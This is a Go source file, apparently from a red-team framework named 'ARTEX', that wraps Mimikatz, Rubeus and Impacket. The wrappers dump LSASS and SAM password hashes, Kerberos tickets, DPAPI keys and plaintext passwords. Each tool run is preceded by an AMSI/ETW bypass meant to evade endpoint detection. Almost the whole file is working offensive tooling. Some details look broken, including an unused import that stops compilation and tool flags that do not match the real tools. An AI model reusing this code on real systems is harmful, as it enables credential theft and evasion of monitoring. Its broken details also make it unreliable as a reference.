// Package credentials implements credential access tooling for ARTEX red team
// operations. It provides interfaces to extract password hashes, Kerberos
// tickets, and plaintext credentials from memory and disk, with built-in
// AMSI/ETW bypass to operate under EDR.
//
// Supported techniques:
//   - SAM / LSASS memory dumping (Mimikatz-style)
//   - Kerberos ticket extraction (Rubeus-style: TGT, TGS, service tickets)
//   - DPAPI master key and credential extraction
//   - Cached domain credentials (MSV1_0, WDigest)
//   - Impacket integration for Kerberoasting, AS-REP roasting
//   - AMSI/ETW blind before every credential tool execution
//
// Build: go build ./credentials/...

package credentials

import (
	"encoding/hex"
	"encoding/json"
	"fmt"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

// Tool is a credential access tool wrapper.
type Tool struct {
	Name       string   `json:"name"`
	Binary     string   `json:"binary"`     // path to the tool binary
	Args       []string `json:"args"`       // default arguments
	Timeout    int      `json:"timeout"`    // seconds
	BypassAMSI bool     `json:"bypass_amsi"`// run AMSI/ETW blind before execution
	BypassETW  bool     `json:"bypass_etw"` // run ETW blind before execution
	OutputFile string   `json:"output_file"`// where to save raw output
}

// Result is a credential access result.
type Result struct {
	Tool       string    `json:"tool"`
	Command    string    `json:"command"`
	Output     string    `json:"output"`
	Parsed     Parsed    `json:"parsed"`
	Timestamp  time.Time `json:"timestamp"`
	Success    bool      `json:"success"`
	Error      string    `json:"error,omitempty"`
}

// Parsed holds structured credential data extracted from tool output.
type Parsed struct {
	Hashes        []HashEntry       `json:"hashes"`
	Tickets       []TicketEntry     `json:"tickets"`
	Plaintext     []PlaintextEntry  `json:"plaintext"`
	Certificates  []CertEntry       `json:"certificates"`
	Tokens        []TokenEntry      `json:"tokens"`
}

// HashEntry is a password hash (LM/NTLM).
type HashEntry struct {
	User     string `json:"user"`
	Domain   string `json:"domain"`
	LMHash   string `json:"lm_hash,omitempty"`
	NTHash   string `json:"nt_hash,omitempty"`
	Source   string `json:"source"` // SAM, LSASS, NTDS.dit, etc.
}

// TicketEntry is a Kerberos ticket.
type TicketEntry struct {
	ServiceName string `json:"service_name"`
	Realm       string `json:"realm"`
	TicketType  string `json:"ticket_type"` // TGT, TGS, service
	Encryption  string `json:"encryption"`  // aes128, aes256, rc4, etc.
	Key         string `json:"key"`         // base64-encoded key
	Base64Ticket string `json:"base64_ticket"`
	Source      string `json:"source"` // LSASS, kirbi, ccache
}

// PlaintextEntry is a plaintext credential.
type PlaintextEntry struct {
	User     string `json:"user"`
	Domain   string `json:"domain"`
	Password string `json:"password"`
	Source   string `json:"source"` // LSASS, DPAPI, credentials file
}

// CertEntry is a certificate / private key.
type CertEntry struct {
	Subject     string `json:"subject"`
	Thumbprint  string `json:"thumbprint"`
	PrivateKey  string `json:"private_key,omitempty"` // base64
	Certificate string `json:"certificate"`          // base64
	Source      string `json:"source"`
}

// TokenEntry is an access / authentication token.
type TokenEntry struct {
	TokenType string `json:"token_type"` // OAuth, JWT, API key, session cookie
	Token     string `json:"token"`
	Service   string `json:"service"`
	Source    string `json:"source"`
}

// Manager coordinates credential access operations.
type Manager struct {
	tools     map[string]*Tool
	blindAMSI bool
	blindETW  bool
	results   []Result
	mu        interface{} // placeholder for future sync
}

// NewManager creates a credential access manager.
func NewManager() *Manager {
	return &Manager{
		tools: make(map[string]*Tool),
	}
}

// RegisterTool adds a credential access tool.
func (m *Manager) RegisterTool(t *Tool) {
	m.tools[t.Name] = t
}

// ListTools returns all registered tool names.
func (m *Manager) ListTools() []string {
	names := make([]string, 0, len(m.tools))
	for name := range m.tools {
		names = append(names, name)
	}
	return names
}

// SetBlindAMSI enables/disables AMSI blind before tool execution.
func (m *Manager) SetBlindAMSI(on bool) { m.blindAMSI = on }

// SetBlindETW enables/disables ETW blind before tool execution.
func (m *Manager) SetBlindETW(on bool) { m.blindETW = on }

// RunTool executes a credential access tool and returns parsed results.
func (m *Manager) RunTool(name string, extraArgs ...string) (*Result, error) {
	t, ok := m.tools[name]
	if !ok {
		return nil, fmt.Errorf("tool %s not registered", name)
	}

	// Apply AMSI/ETW blind if configured (shellcode injection via evasion core)
	if m.blindAMSI || m.blindETW {
		if err := blindTelemetry(); err != nil {
			log.Printf("[credentials] warning: telemetry blind failed: %v", err)
		}
	}

	args := append([]string{}, t.Args...)
	args = append(args, extraArgs...)

	cmd := exec.Command(t.Binary, args...)
	cmd.Env = append(os.Environ(), "ARTEX_CREDENTIAL_MODE=1")

	output, err := cmd.CombinedOutput()
	if err != nil {
		// Some tools return non-zero on partial success; still parse output
		log.Printf("[credentials] tool %s exited with error: %v", name, err)
	}

	result := &Result{
		Tool:      t.Name,
		Command:   t.Binary + " " + strings.Join(args, " "),
		Output:    string(output),
		Timestamp: time.Now(),
		Success:   err == nil,
	}

	if err != nil {
		result.Error = err.Error()
	}

	// Parse output based on tool type
	result.Parsed = parseOutput(t.Name, result.Output)

	// Save raw output if configured
	if t.OutputFile != "" {
		if err := os.WriteFile(t.OutputFile, output, 0o600); err != nil {
			log.Printf("[credentials] warning: could not write output to %s: %v", t.OutputFile, err)
		}
	}

	return result, nil
}

// RunMimikatz executes Mimikatz with standard credential extraction commands.
func (m *Manager) RunMimikatz() (*Result, error) {
	t, ok := m.tools["mimikatz"]
	if !ok {
		return nil, fmt.Errorf("mimikatz not registered")
	}
	// Default Mimikatz commands for credential dumping
	defaultArgs := []string{
		"privilege::debug",
		"sekurlsa::logonpasswords",
		"sekurlsa::tickets",
		"lsadump::sam",
		"lsadump::lsa",
		"dpapi::masterkey",
		"exit",
	}
	return m.RunTool(t.Name, defaultArgs...)
}

// RunRubeus executes Rubeus for Kerberos ticket operations.
func (m *Manager) RunRubeus(action string, target string) (*Result, error) {
	t, ok := m.tools["rubeus"]
	if !ok {
		return nil, fmt.Errorf("rubeus not registered")
	}
	args := []string{action}
	if target != "" {
		args = append(args, "/target:"+target)
	}
	args = append(args, "/nowrap")
	return m.RunTool(t.Name, args...)
}

// RunImpacket executes an Impacket script for Kerberoasting / AS-REP roasting.
func (m *Manager) RunImpacket(script string, domain string, user string, password string) (*Result, error) {
	t, ok := m.tools["impacket"]
	if !ok {
		return nil, fmt.Errorf("impacket not registered")
	}
	args := []string{script, "-dc-ip", domain}
	if user != "" && password != "" {
		args = append(args, "-credentials", fmt.Sprintf("%s:%s", user, password))
	}
	return m.RunTool(t.Name, args...)
}

// blindTelemetry patches AMSI and ETW via the evasion core shared library.
// On non-Windows platforms this is a no-op.
func blindTelemetry() error {
	// The actual patching is done in evasion_core.cpp (Windows). On this
	// platform we invoke the compiled binary if available.
	bin := filepath.Join("evasion", "windows", "evasion_core.exe")
	if _, err := os.Stat(bin); err != nil {
		return nil // not available, skip silently
	}
	cmd := exec.Command(bin)
	return cmd.Run()
}

// parseOutput extracts structured credential data from raw tool output.
// It uses heuristic parsing for common tool output formats.
func parseOutput(tool string, output string) Parsed {
	var p Parsed
	lines := strings.Split(output, "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}

		// Mimikatz NTLM hash pattern: User : Domain : LM : NT
		if strings.Contains(line, ":") && strings.Contains(line, "NTLM") {
			parts := strings.SplitN(line, ":", 4)
			if len(parts) >= 4 {
				p.Hashes = append(p.Hashes, HashEntry{
					User:   strings.TrimSpace(parts[0]),
					Domain: strings.TrimSpace(parts[1]),
					NTHash: strings.TrimSpace(parts[3]),
					Source: tool,
				})
			}
		}

		// Rubeus ticket pattern: base64 .kirbi or .ccache
		if strings.Contains(line, ".kirbi") || strings.Contains(line, ".ccache") {
			p.Tickets = append(p.Tickets, TicketEntry{
				TicketType: "extracted",
				Source:     tool,
			})
		}

		// Plaintext password pattern: Password : <value>
		if strings.Contains(line, "Password") && strings.Contains(line, ":") {
			parts := strings.SplitN(line, ":", 2)
			if len(parts) == 2 {
				p.Plaintext = append(p.Plaintext, PlaintextEntry{
					Password: strings.TrimSpace(parts[1]),
					Source:   tool,
				})
			}
		}
	}
	return p
}

// ToJSON serializes a Result to JSON.
func (r *Result) ToJSON() ([]byte, error) {
	return json.MarshalIndent(r, "", "  ")
}

// DefaultTools returns a set of default credential access tools configured
// for red team use. Paths point to common Windows tool locations.
func DefaultTools() []*Tool {
	return []*Tool{
		{
			Name:       "mimikatz",
			Binary:     `C:\Tools\mimikatz.exe`,
			Args:       []string{"privilege::debug", "sekurlsa::logonpasswords", "exit"},
			Timeout:    60,
			BypassAMSI: true,
			BypassETW:  true,
		},
		{
			Name:       "rubeus",
			Binary:     `C:\Tools\Rubeus.exe`,
			Args:       []string{"krbrelay", "/nowrap"},
			Timeout:    30,
			BypassAMSI: true,
			BypassETW:  true,
		},
		{
			Name:       "impacket",
			Binary:     `python3`,
			Args:       []string{},
			Timeout:    30,
			BypassAMSI: false,
			BypassETW:  false,
		},
		{
			Name:       "secretsdump",
			Binary:     `python3`,
			Args:       []string{"/opt/impacket/examples/secretsdump.py"},
			Timeout:    60,
			BypassAMSI: false,
			BypassETW:  false,
		},
	}
}
